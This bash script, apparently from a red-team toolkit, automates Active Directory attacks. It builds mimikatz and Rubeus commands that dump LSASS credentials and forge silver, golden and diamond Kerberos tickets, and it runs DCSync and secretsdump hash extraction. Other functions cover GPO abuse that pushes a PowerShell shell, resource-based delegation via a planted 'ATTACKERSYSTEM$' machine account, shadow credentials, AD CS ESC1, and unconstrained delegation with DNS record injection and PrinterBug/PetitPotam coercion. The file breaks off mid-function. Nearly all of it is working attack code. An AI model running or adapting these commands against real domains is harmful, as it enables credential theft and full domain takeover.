#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

perform_kerberoast_rubeus() {
    if [[ -z "$hash_file" ]]; then
        hash_file="hashes.kerberoast"
    fi
    download_rubeus
    echo '.\Rubeus.exe kerberoast /outfile:'$hash_file';'
    upload_file $hash_file
}

perform_silverticket_windows() {
    if [[ -z "$username" ]] || [[ -z "$domain" ]] || [[ -z "$target_hostname" ]]; then
        echo "Username, domain, and target IP/host address must be set before running SilverTicket command."
        return 1
    fi
    if [[ -z "$target_service" ]]; then
        target_service="http"
    fi
    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz_silverticket.log"
    fi
    echo '$sid = whoami /user | findstr '$username' | ForEach-Object {$parts = $_.Split('"' '"'); $parts[1]} | ForEach-Object {$last_index=$_.LastIndexOf('"'-'"'); $_.Substring(0,$last_index)}'
    echo '.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit > '"$mimikatz_log"';'
    echo '$mimikatz_log = Get-Content '$mimikatz_log' -Raw;'
    echo '$matches = $mimikatz_log | Select-String -Pattern "(?s)iis_service.*?SHA1"'
    echo '$ntlm_hash = $matches.Matches.Value | findstr NTLM | ForEach-Object {$last_index=$_.LastIndexOf('"':'"'); $_.SubString($last_index+2)}'
    echo '$username = "'$username'"'
    echo '$domain = "'$domain'"'
    echo '$target = "'$target_hostname'"'
    echo '$target_service = "'$target_service'"'
    echo '.\mimikatz.exe "kerberos::golden /sid:$sid /domain:$domain /ptt /target:$target /service:$target_service /rc4:$ntlm_hash /user:$username" exit'

}

perform_impacket_silverticket() {
    output=$(run_impacket_lookupsid)
    domain_sid=$(echo "$output" | grep -oP 'Domain SID is: \K[^:]+')

}


perform_golden_ticket_windows() {
    local target_dcsync_username=krbtgt
    perform_dcsync_mimikatz
    local hash_option=""
    if [[ -z "$ntlm_hash" ]]; then
        echo "NTLM hash is not set. Assuming you have already created it in powershell as \$ntlm_hash variable"
        hash_option="$ntlm_hash"
    else
        hash_option="$ntlm_hash"
    fi
    if [[ -z $target_domain_fqdn ]]; then
        echo "Target domain FQDN must be set for golden ticket creation."
        return 1
    fi
    echo "\$domain_sid = .\mimikatz.exe \"sid::lookup /name:$domain\" \"exit\" | Select-String 'SID ' | ForEach-Object {\$parts = \$_ -split ':'; \$parts[1].Trim() }"
    echo '.\mimikatz.exe "kerberos::purge" exit'
    local domain_sid_option
    if [[ -z "$domain_sid" ]]; then
        echo "Domain SID is not set. Assuming you have already created it in powershell as \$domain_sid variable"
        domain_sid_option="\$domain_sid"
    else
        domain_sid_option="$domain_sid"
    fi
    if [[ -z $target_username ]]; then
        echo "Target username must be set for golden ticket creation."
        return 1
    fi
    echo '.\mimikatz.exe "kerberos::golden /user:'$target_username' /domain:'$target_domain_fqdn' /sid:'$domain_sid_option' /rc4:$ntlm_hash /ptt" exit'
    echo '.\mimikatz.exe "kerberos::golden /user:'$target_username' /domain:'$target_domain_fqdn' /sid:'$domain_sid_option' /aes256:$aes256_hash /ptt" exit'
    echo '.\mimikatz.exe "kerberos::golden /user:'$target_username' /domain:'$target_domain_fqdn' /sid:'$domain_sid_option' /'$target_dcsync_username':'$hash_option' /ptt" exit'
}

perform_diamond_ticket_windows() {
    local target_dcsync_username=krbtgt
    perform_dcsync_mimikatz
    if [[ -z $target_ticket_username ]]; then
        target_ticket_username="Administrator"
        echo "Target ticket username is not set. Defaulting to Administrator."
    fi
    if [[ -z $target_ticket_userid ]]; then
        target_ticket_userid="500"
        echo "Target ticket user ID is not set. Defaulting to 500."
    fi
    if [[ -z $krbkey ]]; then
        echo "krbkey is not set here. Assuming you created it via aes256_hash"
        krbkey="\$aes256_hash"
    fi    
    if [[ -z $username ]] || [[ -z $password ]]; then
        echo "Username and password must be set for diamond ticket creation."
        return 1
    fi
    if [[ -z $target_groups ]]; then
        target_groups="512,513"
    fi
    if [[ -z $target_service_name ]]; then
        target_service_name="cifs/$target_dc.$target_domain_fqdn"
    fi
    local ticket_output_filename="diamond_ticket.txt"
    echo ".\Rubeus.exe diamond /domain:$domain /user:$username /password:$password /dc:$target_dc.$target_domain_fqdn /enctype:AES256 /krbkey:$krbkey /ticketuser:$target_ticket_username /tickeruserid:$target_ticket_userid /group:$target_groups /nowrap > $ticket_output_filename"
    echo "\$matched = \$false; \$counter = 0; Get-Content $ticket_output_filename | ForEach-Object { \
        if (\$matched) {
            \$counter++
            if (\$counter -eq 4) {
                \$_.Trim()
            }
        }
        elseif ((\$_ -cmatch [regex]::Escape(\"Encrypting Modified TGT\"))) {
            \$matched = \$true
        }
    } > $target_ticket_username.base64.kirbi.ticket"
    echo "\$ticket = Get-Content $target_ticket_username.base64.kirbi.ticket"
    echo ".\Rubeus.exe asktgs /ticket:\$ticket /service:$target_service_name /ptt"
}

perform_golden_ticket_linux() {
    run_impacket_golden_ticket
}

perform_gpo_changeowner_windows_command() {
    get_perform_gpo_changeowner_windows_command

}

get_perform_gpo_changeowner_windows_command() {
    if [[ -z "$gpo_owner_username" ]] || [[ -z "$gpo_owner_password" ]] || [[ -z "$target_gpo" ]]; then
        echo "GPO owner username, password, and target IP address must be set before running GPO abuse."
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running GPO abuse."
        return 1
    fi
    get_powerview
    echo "\$SecPassword = ConvertTo-SecureString '$gpo_owner_password' -AsPlainText -Force"
    echo "\$Cred = New-Object System.Management.Automation.PSCredential('$domain\\$gpo_owner_username', \$SecPassword)"
    echo "Set-DomainObjectOwner -Credential \$Cred -Identity '$target_gpo' -OwnerIdentity $domain\\$target_username"
}

perform_gpo_abuse_linux() {
    if [[ ! -d "gpo_abuse" ]]; then
        echo "Creating gpo_abuse directory..."
        mkdir -p "gpo_abuse"
    fi
    if [[ -z "$gpo_owner_username" ]] || [[ -z "$gpo_owner_password" ]] || [[ -z "$gpo_id" ]]; then
        echo "GPO owner username, password, and GPO id must be set before running GPO abuse."
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address must be set before running GPO abuse."
        return 1
    fi
    if [[ ! -d pyGPOAbuse ]]; then
        git clone https://github.com/Hackndo/pyGPOAbuse.git
    fi
    if [[ -z "$cmd" ]]; then
        echo "Command file already exists, skipping command generation."
    else
        cmd=$(get_powershell_interactive_shell)
    fi
    pushd pyGPOAbuse || exit 1
    python3 pygpoabuse.py $domain/$gpo_owner_username:$gpo_owner_password -gpo-id $gpo_id -command "$cmd" -dc-ip $dc_ip -f
    popd || exit 1
}

get_controlled_computer_hash() {
    
    run_impacket_secretsdump
    if [[ -z "$controlled_computer_name" ]]; then
        echo "Controlled computer name must be set before getting its hash."
        return 1
    fi
    local escaped_controlled_computer_name=$(echo "$controlled_computer_name" | sed 's/\$/\\\$/')
    ntlm_hash=$(cat $hash_file.secrets | grep "$escaped_controlled_computer_name" | tail -n 1 | awk -F: '{print $3}')
    echo "NTLM hash for $controlled_computer_name: $ntlm_hash"
    controlled_computer_hash=$ntlm_hash
    rbcd_ntlm_hash=$ntlm_hash
    rbcd_username=$controlled_computer_name
}

perform_rbcd_linux() {
    download_powerview
    echo "Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {\$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID \$_.SecurityIdentifier.value) -Force; \$_} | Where-Object { \$_.ActiveDirectoryRights -like '*GenericWrite*' }"
    if [[ -z "$controlled_computer_name" ]]; then
        echo "Assuming you don't have a controlled computer name"
    fi
    if [[ -z "$controlled_computer_pass" ]] && [[ -z "$controlled_computer_hash" ]]; then
        echo "Assuming you don't have a controlled computer password or hash"
    fi
    if [[ -z "$domain_fqdn" ]] || [[ -z "$rbcd_username" ]]; then
        echo "Domain FQDN, rbcd_username must be set before running RBCD."
        return 1
    fi
    if [[ -z "$rbcd_password" ]] && [[ -z "$rbcd_ntlm_hash" ]] && [[ -z "$KRB5CCNAME" ]]; then
        echo "rbcd_password or NTLM hash or KRB5CCNAME must be set before running RBCD."
        return 1
    fi
    if [[ -z "$target_computer" ]]; then
        echo "Target computer must be set before running RBCD."
        return 1
    fi
    if [[ -z $dc_host ]]; then
        echo "DC host must be set before running RBCD."
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address must be set before running RBCD."
        return 1
    fi
    if [[ ! -z $hash_file ]]; then
        echo "Found hash file: $hash_file"
        echo "Going to reset it"
        hash_file=""
    fi
    local prepend_variables
    local credentials="$domain_fqdn/$rbcd_username"
    if [[ ! -z "$rbcd_password" ]]; then
        credentials="$credentials:'$rbcd_password'"
    elif [[ ! -z "$rbcd_ntlm_hash" ]]; then
        credentials="$credentials -hashes :$rbcd_ntlm_hash"
    elif [[ ! -z "$KRB5CCNAME" ]]; then
        credentials="$credentials -k -no-pass"
        prepend_variables="KRB5CCNAME=$KRB5CCNAME "
    fi
    local command=""
    if [[ ! -z "$controlled_computer_name" ]] && [[ ! -z "$controlled_computer_pass"  || ! -z "$controlled_computer_hash" ]]; then
        echo "Using controlled computer name: $controlled_computer_name"
    else
        controlled_computer_name='ATTACKERSYSTEM$'
        controlled_computer_pass='Summer2018!'
        command="${prepend_variables}addcomputer.py -computer-name \"$controlled_computer_name\" -computer-pass \"$controlled_computer_pass\" -dc-host $dc_host -domain-netbios $domain $credentials"
        echo "Running command: $command"
        eval "$command"
    fi
    if [[ ! -z "$msdsspn" ]]; then
        target_spn=$msdsspn
    fi
    if [[ -z "$target_spn" ]]; then
        target_spn=cifs/$target_computer.$domain_fqdn
        echo "Using default target SPN: $target_spn"
    fi
    echo "Reading the attribute"
    command="${prepend_variables}rbcd.py -delegate-to \"$target_computer\$\" -dc-ip \"$dc_ip\" -action 'read' $credentials"
    echo "Running command: $command"
    eval "$command"
    echo "Appending value to the msds-allowedtoactonbehalfofotheridentity attribute"
    command="${prepend_variables}rbcd.py -delegate-from \"$controlled_computer_name\" -delegate-to \"$target_computer\$\" -dc-ip \"$dc_ip\" -action 'write' $credentials"
    echo "Running command: $command"
    eval "$command"
    local username="$controlled_computer_name"
    local password="$controlled_computer_pass"
    if [[ ! -z "$KRB5CCNAME" ]]; then
        KRB5CCNAME=""
    fi
    if [[ ! -z "$dc_host" ]]; then
        dc_host=""
    fi
    if run_impacket_getST; then
        echo "Successfully obtained ST ccache."
    else
        echo "Failed to obtain ST ccache."
        return 1
    fi
    krb5="Administrator@$target_spn@${domain_fqdn^^}.ccache"
    krb5=$(echo "$krb5" | sed 's/\//_/g')
    if [[ ! -f "$krb5" ]]; then
        echo "Failed to find ST ccache: $krb5"
        return 1
    else
        echo "Found ST ccache: $krb5"
        KRB5CCNAME="$krb5"
        target_ip=$target_computer.$domain_fqdn
    fi

}

perform_rbcd_windows() {

    download_powerview
    download_rubeus
    download_powermad
    echo 'New-MachineAccount -MachineAccount attackersystem -Password $(ConvertTo-SecureString 'Summer2018!' -AsPlainText -Force)'
    echo '$ComputerSid = Get-DomainComputer attackersystem -Properties objectsid | Select -Expand objectsid'
    echo '$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($ComputerSid))" '
    echo '$SDBytes = New-Object byte[] ($SD.BinaryLength)'
    echo '$SD.GetBinaryForm($SDBytes, 0)'
    if [[ -z $target_computer ]]; then
        echo "Target computer must be set before running S4U2Self impersonation."
        return 1
    fi
    echo "\$TargetComputer = \"$target_computer\""
    echo "Get-DomainComputer \$TargetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=\$SDBytes}"
    echo './Rubeus.exe hash /password:Summer2018!'
    if [[ -z $target_rc4 ]]; then
        echo "Target RC4 hash must be set before running S4U2Self impersonation."
        return 1
    fi
    if [[ -z $target_username ]]; then
        echo "Target user must be set before running S4U2Self impersonation."
        return 1
    fi
    if [[ -z $target_domain ]]; then
        echo "Target domain must be set before running S4U2Self impersonation."
        return 1
    fi
    echo "./Rubeus.exe s4u /user:attackersystem$ /rc4:$target_rc4 /impersonateuser:$target_username /msdsspn:cifs/$target_computer.$target_domain /ptt /nowrap"
    if [[ -f administrator.kirbi.base64 ]]; then
        if [[ ! -f administrator.kirbi ]]; then
            base64 -d administrator.kirbi.base64 > administrator.kirbi
        fi
        if [[ ! -f administrator.ccache ]]; then
            ticketConverter.py administrator.kirbi administrator.ccache
        fi
    fi
    export KRB5CCNAME="administrator.ccache"
    target_ip=$target_computer.$target_domain

}

get_krb5_conf() {

    if [[ -z $domain_fqdn ]]; then
        echo "Domain FQDN must be set before getting krb5.conf."
        return 1
    fi
    if [[ -z $dc_host ]]; then
        echo "DC host must be set before getting krb5.conf."
        return 1
    fi
    local domain_fqdn_local=${domain_fqdn^^}

echo "
[libdefaults]
    default_realm = $domain_fqdn_local
    dns_lookup_realm = false
    dns_lookup_kdc = false
[realms]
    $domain_fqdn_local = {
        kdc = $dc_host
        admin_server = $dc_host
    }
"

}

perform_target_kerberoast() {
    echo "Running Target Kerberoasting..."
    local url="https://github.com/ShutdownRepo/targetedKerberoast/archive/refs/heads/main.zip"
    local targetedKerberoast_dir="targetedKerberoast"
    if [[ ! -d $targetedKerberoast_dir ]]; then
        echo "Downloading targetedKerberoast..."
        wget -q -O "$targetedKerberoast_dir.zip" "$url"
        unzip -q "$targetedKerberoast_dir.zip"
        mv targetedKerberoast-main "$targetedKerberoast_dir"
        rm "$targetedKerberoast_dir.zip"
    fi
    local request_user_option=""
    if [[ ! -z "$target_username" ]]; then
        request_user_option="--request-user $target_username"
    fi
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, password must be set before running"
        return 1
    fi
    if [[ -z "$dc_ip" ]]; then
        echo "DC IP address is not set. Please set it before running"
        return 1
    fi
    if [[ ! -z "$target_username" ]]; then
        hash_file="hashes.kerberoast.$target_username"
    else
        hash_file="hashes.kerberoast.$domain.from_$username"
    fi    
    if [[ -f $hash_file ]]; then
        echo "Hash file $hash_file already exists, skipping targetedKerberoast execution."
        return 0
    fi
    pushd "$targetedKerberoast_dir" || exit 1
    local command="python3 targetedKerberoast.py -v -d \"$domain\" -u \"$username\" -p \"$password\" --dc-ip \"$dc_ip\" -o \"$hash_file\" $request_user_option"
    echo "Running command: $command"
    eval "$command"
    popd || exit 1
    if [[ -f "$targetedKerberoast_dir/$hash_file" ]]; then
        cp -f "$targetedKerberoast_dir/$hash_file" .
    fi
}


#change password using powerview
perform_change_password_powerview() {
    change_password_powerview
}

change_password_powerview() {
    local create_cred=true
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running" 
        echo "Assuming this is your intention"       
        create_cred=false
    fi
    if [[ -z "$target_username" ]] || [[ -z "$target_password" ]]; then
        echo "You need to set the target username and password."
        return 1
    fi
    download_powerview
    if [[ $create_cred == true ]]; then
        echo "\$SecPassword = ConvertTo-SecureString '$password' -AsPlainText -Force"
        echo "\$Cred = New-Object System.Management.Automation.PSCredential('$domain\\$username', \$SecPassword)"
        echo "\$UserPassword = ConvertTo-SecureString '$target_password' -AsPlainText -Force"
        echo "Set-DomainUserPassword -Identity $target_username -AccountPassword \$UserPassword -Credential \$Cred"
    else
        echo "\$UserPassword = ConvertTo-SecureString '$target_password' -AsPlainText -Force"
        echo "Set-DomainUserPassword -Identity $target_username -AccountPassword \$UserPassword"
    fi
}

#change password using samba net
perform_change_password_samba() {
    change_password_samba
}

change_password_samba() {
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running"
        return 1
    fi
    if [[ -z "$target_username" ]] || [[ -z "$target_password" ]]; then
        echo "You need to set the target username and password."
        return 1
    fi
    if [[ -z "$dc_host" ]]; then
        echo "DC host is not set."
        return 1
    fi

    local samba_command="net rpc password -d 0 '$target_username' '$target_password' -U '$domain'/'$username'%'$password' -S '$dc_host'"
    echo "$samba_command"
    eval "$samba_command" | tee -a $log_dir/samba_password_change.log

}


perform_shadow_credentials_exe() {
    echo "Performing shadow credentials..."
    if [[ -z "$target_username" ]]; then
        target_username="Administrator"
        echo "No target username provided, using default $target_username"
    fi
    cp $SCRIPTDIR/../../tools/Whisker/Whisker-main/Whisker/bin/Release/Whisker.exe .
    generate_windows_download Whisker.exe
    echo ".\Whisker.exe add /target:$target_username"
}
#shadow credentials
#ca/pki needs to be setup to do this

perform_shadow_credentials() {
    local url="https://github.com/ShutdownRepo/pywhisker/archive/refs/heads/main.zip"
    local pywhisker_dir="pywhisker"
    if [[ ! -d $pywhisker_dir ]]; then
        echo "Downloading pywhisker..."
        wget -q -O "$pywhisker_dir.zip" "$url"
        unzip -q "$pywhisker_dir.zip"
        mv pywhisker-main "$pywhisker_dir"
        rm "$pywhisker_dir.zip"
    fi
    pywhisker_dir="$pywhisker_dir/pywhisker"
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running"
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running"
        return 1
    fi
    pushd "$pywhisker_dir" || exit 1
    echo python3 pywhisker.py -d "$domain" -u "$username" -p "$password" --target "'$target_username'" --action "add"
    local result=$(python3 pywhisker.py -d "$domain" -u "$username" -p "$password" --target "'$target_username'" --action "add")
    local pfx_file=$(echo "$result" | grep -oP 'at path: \K.*')
    local pfx_password=$(echo "$result" | grep -oP 'with password: \K.*')
    popd || exit 1
    if [[ -z "$pfx_file" ]] || [[ -z "$pfx_password" ]]; then
        echo "Failed to retrieve PFX file or password."
        return 1
    fi    
    url="https://github.com/dirkjanm/PKINITtools/archive/refs/heads/master.zip"
    local pkinittools_dir="PKINITtools"
    if [[ ! -d $pkinittools_dir ]]; then
        echo "Downloading PKINITtools..."
        wget -q -O "$pkinittools_dir.zip" "$url"
        unzip -q "$pkinittools_dir.zip"
        mv PKINITtools-master "$pkinittools_dir"
        rm "$pkinittools_dir.zip"
    fi
    if [[ -z $ccache_file ]]; then
        ccache_file="${domain}_${target_username}.ccache"
    fi
    pushd "$pkinittools_dir" || exit 1
    python3 gettgtpkinit.py -cert-pfx ../$pywhisker_dir/$pfx_file -pfx-pass $pfx_password "$domain/$target_username" "$ccache_file"
    popd || exit 1
}

perform_adcsesc1() {
    if [[ -z $username ]]; then
        echo "Username is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $domain ]]; then
        echo "Domain is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $password ]]; then
        echo "Password is not set. Please set it before running"
        return 1        
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP is not set. Please set it before running"
        return 1        
    fi
    PATTERN="*Certipy.txt"
    if find . -maxdepth 1 -name "$PATTERN" | grep -q .; then
        echo "Found existing Certipy data files."
    else
        echo "No existing Certipy data files found."
        echo "Running certipy-ad find to collect AD CS data..."
        certipy-ad find -u $username@$domain -p "$password" -dc-ip $dc_ip -vulnerable -enabled
    fi
    file=$(find . -maxdepth 1 -name "$PATTERN" | head -n 1)
    if [[ -f "$file" ]]; then
        echo "$file already exists, skipping AD CS data collection."
        ca_name=$(cat "$file" | grep 'CA Name' | awk -F': ' '{print $2}')
        echo "Using CA Name: $ca_name"
        if [[ -z $template_name ]]; then
            template_name=$(cat "$file" | grep 'Template Name' | awk -F': ' '{print $2}')
            echo "Using Template Name: $template_name"
        fi
    else
        echo "No existing AD CS data found, proceeding with data collection."
        return 1
    fi
    if [[ -z $ca_name ]]; then
        echo "CA name is not set. Please set it before running"
        return 1        
    fi    
    if [[ ! -f "adcs_esc1_req.cer.pfx" ]]; then
        echo "No existing certificate request found, proceeding with request."
        local command="certipy-ad req -dc-ip $dc_ip -u $username@$domain -p \"$password\" -ca $ca_name -target $target_ip -template $template_name -upn administrator@$domain -out adcs_esc1_req.cer"
        echo "$command"
        eval $command
    else
        echo "Certificate request already exists, skipping request generation."
    fi
    if [[ ! -f 'administrator.ccache' ]]; then
        echo "No existing ccache file found, proceeding with ticket generation."
        certipy-ad auth -pfx adcs_esc1_req.cer.pfx -dc-ip $dc_ip
    else
        echo "Ccache file already exists, skipping ticket generation."
    fi
}

download_coercer() {
    local url="https://github.com/p0dalirius/Coercer/archive/refs/heads/master.zip"
    if [[ ! -d "Coercer" ]]; then
        wget -q -O master.zip $url
        unzip -q master.zip
        mv Coercer-master Coercer
        rm master.zip
    fi
}

download_krbrelayx() {
    if [[ ! -d "krbrelayx" ]]; then
        echo "Downloading krbrelayx repository..."
        wget -q -O master.zip https://github.com/dirkjanm/krbrelayx/archive/refs/heads/master.zip
        unzip -q master.zip
        mv krbrelayx-master krbrelayx
        rm master.zip
    fi
}

perform_user_unconstrained_delegation() {
    
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$domain" ]]; then
        echo "username, password and domain must be set before running this function."
        return 1
    fi
    if [[ -z "$kud_username" ]] || [[ -z "$kud_password" ]]; then
        echo "kud_username and kud_password must be set before running this function."
        return 1
    fi
    if [[ -z "$dc_ip" ]] || [[ -z "$dc_hostname" ]]; then
        echo "dc_ip and dc_hostname must be set before running this function."
        return 1
    fi
    echo "Adding the DC hostname and domain to the hosts file..."
    add_host "$dc_hostname" "$dc_ip"
    add_host "$domain" "$dc_ip"
    if [[  ! -f "windows_hashgenerator.py" ]]; then
        echo "Copying windows_hashgenerator.py..."
        cp "$SCRIPTDIR/../python/windows_hashgenerator.py" .
    fi
    download_krbrelayx    
    if [[ -z "$attacker_ip" ]]; then
        attacker_ip=$(get_host_ip)
    fi
    if [[ -z $attacker_ip ]]; then
        echo "Attacker IP must be set before running this function."
        return 1
    fi
    pushd krbrelayx || exit 1
    if pgrep -f "krbrelayx.py"; then
        echo "krbrelayx is already running, please stop it first."
    else
        ./krbrelayx.py -s "${domain}$kud_username" -p $kud_password -dc-ip $dc_ip 
        return 0
    fi
    ccache_file="$dc_hostname"'$@'$domain'_krbtgt@'$domain'.ccache'
    echo "Checking for ccache file: $ccache_file"
    if [[ -f $ccache_file ]]; then
        echo "Exporting ccache file..."
        export KRB5CCNAME=$(pwd)/$ccache_file
        impacket-secretsdump -just-dc-user jeffadmin -no-pass -k $dc_hostname
    else
        python3 addspn.py -u "$domain\\$username" -p $password  --target-type samname -t "$kud_username" -s 'cifs/attacker.'$domain $dc_ip
        python3 dnstool.py -u "$domain\\$username" -p $password -r "attacker.$domain" -a add -d "$attacker_ip" "$dc_ip"
        python3 printerbug.py "$domain/$username:$password@$dc_hostname" "attacker.$domain"
    fi
    popd || exit 1
}

perform_unconstrained_delegation() {
    local url="https://github.com/dirkjanm/krbrelayx/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "krbrelayx"
    #fix_krbrelayx
    pushd "krbrelayx" || return 1    
    if [[ -z $target_hostname ]] ||  [[ -z $target_domain_fqdn ]] || [[ -z $target_dc ]]; then
        echo "Target hostname, domain, FQDN domain, and DC must be set for unconstrained delegation."
        popd || return 1
        return 1
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP must be set for unconstrained delegation."
        popd || return 1
        return 1
    fi
    if [[ -z $dns_ip ]]; then
        dns_ip=$dc_ip
        echo "DNS IP not set, using DC IP as DNS IP."
    fi
    if [[ -z $attacker_hostname ]]; then
        attacker_hostname="attacker"
        echo "Attacker hostname not set, using default: $attacker_hostname"
    fi
    local target_domain="${target_domain_fqdn%%.*}"
    target_ip=$target_hostname
    run_impacket_secretsdump
    local target_machine_local="$target_domain\\$target_hostname"
    if [[ "$target_machine_local" == *'$' ]]; then
        echo "Target machine local ends with a dollar sign: $target_machine_local"
    else
        target_machine_local="$target_machine_local\$"
    fi
    echo "Target machine local before uppercasing: $target_machine_local"
    target_machine_local=${target_machine_local^^}
    local target_machine_local=$(echo "$target_machine_local" | sed 's/\\/\\\\/g' | sed 's/\$/\\$/g')
    echo "Looking for $target_machine_local in $hash_file.secrets"
    ntlm_hash=$(cat "$hash_file.secrets" | grep "$target_machine_local"| tail -n 1 | awk -F':' '{print $2":"$3}')
    if [[ -z $ntlm_hash ]]; then
        echo "NTLM hash for $target_machine_local not found."
        popd || return 1
        return 1
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $host_ip ]]; then
        echo "Failed to determine host IP."
        popd || return 1
        return 1
    fi
    echo "Found NTLM hash: $ntlm_hash"
    local command="python addspn.py -u $target_machine_local -p $ntlm_hash -s HOST/$attacker_hostname.$target_domain_fqdn -q $target_dc.$target_domain_fqdn"
    echo "Running command: $command"
    eval $command
    command="python addspn.py -u $target_machine_local -p $ntlm_hash -s HOST/$attacker_hostname.$target_domain_fqdn $target_dc.$target_domain_fqdn --additional"
    echo "Running command: $command"
    eval $command
    command="python dnstool.py -u $target_machine_local -p $ntlm_hash -r $attacker_hostname.$target_domain_fqdn -d $host_ip -dns-ip $dns_ip --action add $target_dc.$target_domain_fqdn"
    echo "Running command: $command"
    eval $command
    command="python dnstool.py -u $target_machine_local -p $ntlm_hash -r $attacker_hostname.$target_domain_fqdn -d $host_ip -dns-ip $dns_ip --action query $target_dc.$target_domain_fqdn"
    response=$(eval $command)
    if [[ "$response" != *"Address:"* ]]; then
        echo "DNS query failed"
        echo "$response"
        popd || return 1
        return 1
    fi
    if [[ -z $aes_key_type ]]; then
        aes_key_type="aes256"
    fi
    aes_key=$(cat "$hash_file.secrets" | grep "$target_machine_local"| grep "$aes_key_type" | awk -F':' '{print $3}')
    echo "Found AES key: $aes_key"
    command="python krbrelayx.py -aesKey $aes_key -debug"
    if pgrep -f "krbrelayx.py" > /dev/null; then
        echo "krbrelayx.py is already running"
    else
        echo "Running command: $command"
        eval $command
    fi
    if [[ -z $coerce_method ]]; then
        coerce_method="PetitPotam"
    fi
    ccache_filename="${target_dc^^}\$@${target_domain_fqdn^^}_krbtgt@${target_domain_fqdn^^}.ccache"
    if [[ -f $ccache_filename ]]; then
        echo "Found ccache file: $ccache_filename"
    else
        echo "ccache file not found: $ccache_filename. Going to coerce with $kud_options"
        #command="netexec smb $target_dc.$target_domain_fqdn -u $target_machine_local -H $ntlm_hash -M coerce_plus -o LISTENER=$attacker_hostname.$target_domain_fqdn method=$coerce_method"
        if [[ "$kud_options" == *"use_netexec"* ]]; then
            target_machine_local=$(echo $target_machine_local | sed 's/.*\\\\//g')
            command="netexec smb $target_dc.$target_domain_fqdn -u $target_machine_local -H $ntlm_hash -M coerce_plus -o LISTENER=$attacker_hostname.$target_domain_fqdn method=$coerce_method"
        elif [[ "$kud_options" == *"use_coercer"* ]]; then
            target_machine_local=$(echo $target_machine_local | sed 's/.*\\\\//g')
            command="coercer coerce -u $target_machine_local --hashes $ntlm_hash -t $target_dc.$target_domain_fqdn -l $attacker_hostname.$target_domain_fqdn"
        else
            target_machine_local=$(echo $target_machine_local | sed 's/\\\\/\//g')
            command="python printerbug.py -hashes $ntlm_hash $target_machine_local@$target_dc.$target_domain_fqdn $attacker_hostname.$target_domain_fqdn"
        fi
        echo "Running coercion command: $command"
        eval $command
    fi
    if [[ ! -f $ccache_filename ]]; then
        echo "ccache file still not found: $ccache_filename. Coercion might have failed."
        popd || return 1
        return 1
    else
        local KRB5CCNAME=$ccache_filename
        echo "Using ccache file: $KRB5CCNAME"
        local impacket_additional_options="-just-dc $target_dc"
        target_ip="$dc_ip"
        if [[ -f hashes.dcsync.$dc_ip.ntds ]]; then
            echo "Found existing dcsync hash file: hashes.dcsync.$dc_ip.ntds"
        else
            run_impacket_dcsync
        fi
    fi
    if [[ -f "hashes.dcsync.$dc_ip.ntds" ]]; then
        ntlm_hash=$(cat "hashes.dcsync.$dc_ip.ntds" | grep "Administrator" | awk -F':' '{print $3":"$4}')
        echo "NTLM hash for Administrator: $ntlm_hash"
    fi
    popd || return 1

}

download_coerce_poc() {
    local coerce_poc='https://raw.githubusercontent.com/p0dalirius/windows-coerced-authentication-methods/refs/heads/master/methods/MS-RPRN%20-%20Print%20System%20Remote%20Protocol/65.%20Remote%20call%20to%20RpcRemoteFindFirstPrinterChangeNotificationEx%20(opnum%2065)/coerce_poc.py'
    if [[ ! -f "coerce_poc.py" ]]; then
        echo "Downloading MS-RPRN Coerce PoC..."
        wget $coerce_poc -O coerce_poc.py    
    fi
    if [[ ! -f "coerce_poc.py" ]]; then
        echo "Failed to download coerce_poc.py. Please check your internet connection."
        return 1
    fi
}

perform_ms_rprn() {

    if ! download_coerce_poc; then
        return 1
    fi
    if [[ -z "$domain" ]] || [[ -z "$username" ]] || [[ -z "$password" ]]; then
        echo "Domain, username, and password must be set before running this function."
        return 1
    fi
    if [[ -z "$responder_ip" ]] || [[ -z "$dc_ip" ]]; then
        echo "Responder IP and DC IP must be set before running this function."
        return 1
    fi
    python3 coerce_poc.py -d "$domain" -u "$username" -p "$password" "$responder_ip" "$dc_ip"
}

perform_machine_unconstrained_delegation() {

    download_powerview
    echo 'Get-DomainComputer -Unconstrained'
    echo "nslookup $target_computer"
    download_mimikatz
    echo 'mimikatz.exe "privilege::debug" "sekurlsa::tickets" exit'

}


perform_unconstrained_delegation_windows_user() {
    echo 'cd c:\windows\tasks'
    download_powerview
    echo 'Get-DomainComputer -Unconstrained'
    echo 'Get-DomainComputer -Unconstrained | foreach-object { $_.name; $_.dnshostname; $_.useraccountcontrol}'
    download_rubeus
    echo '.\Rubeus.exe dump /nowrap'
    echo 'net share'
    echo 'icacls c:\shares\engineering'
    echo 'login as james into client02'
    echo '.\Rubeus.exe dump /nowrap'
    if [[ -z $ticket_output_filename ]]; then
        ticket_output_filename="tickets.out"
    fi
    echo ".\Rubeus.exe dump /nowrap > $ticket_output_filename"
    if [[ -z $target_username ]]; then
        echo "Target username is not set"
        return 1
    fi
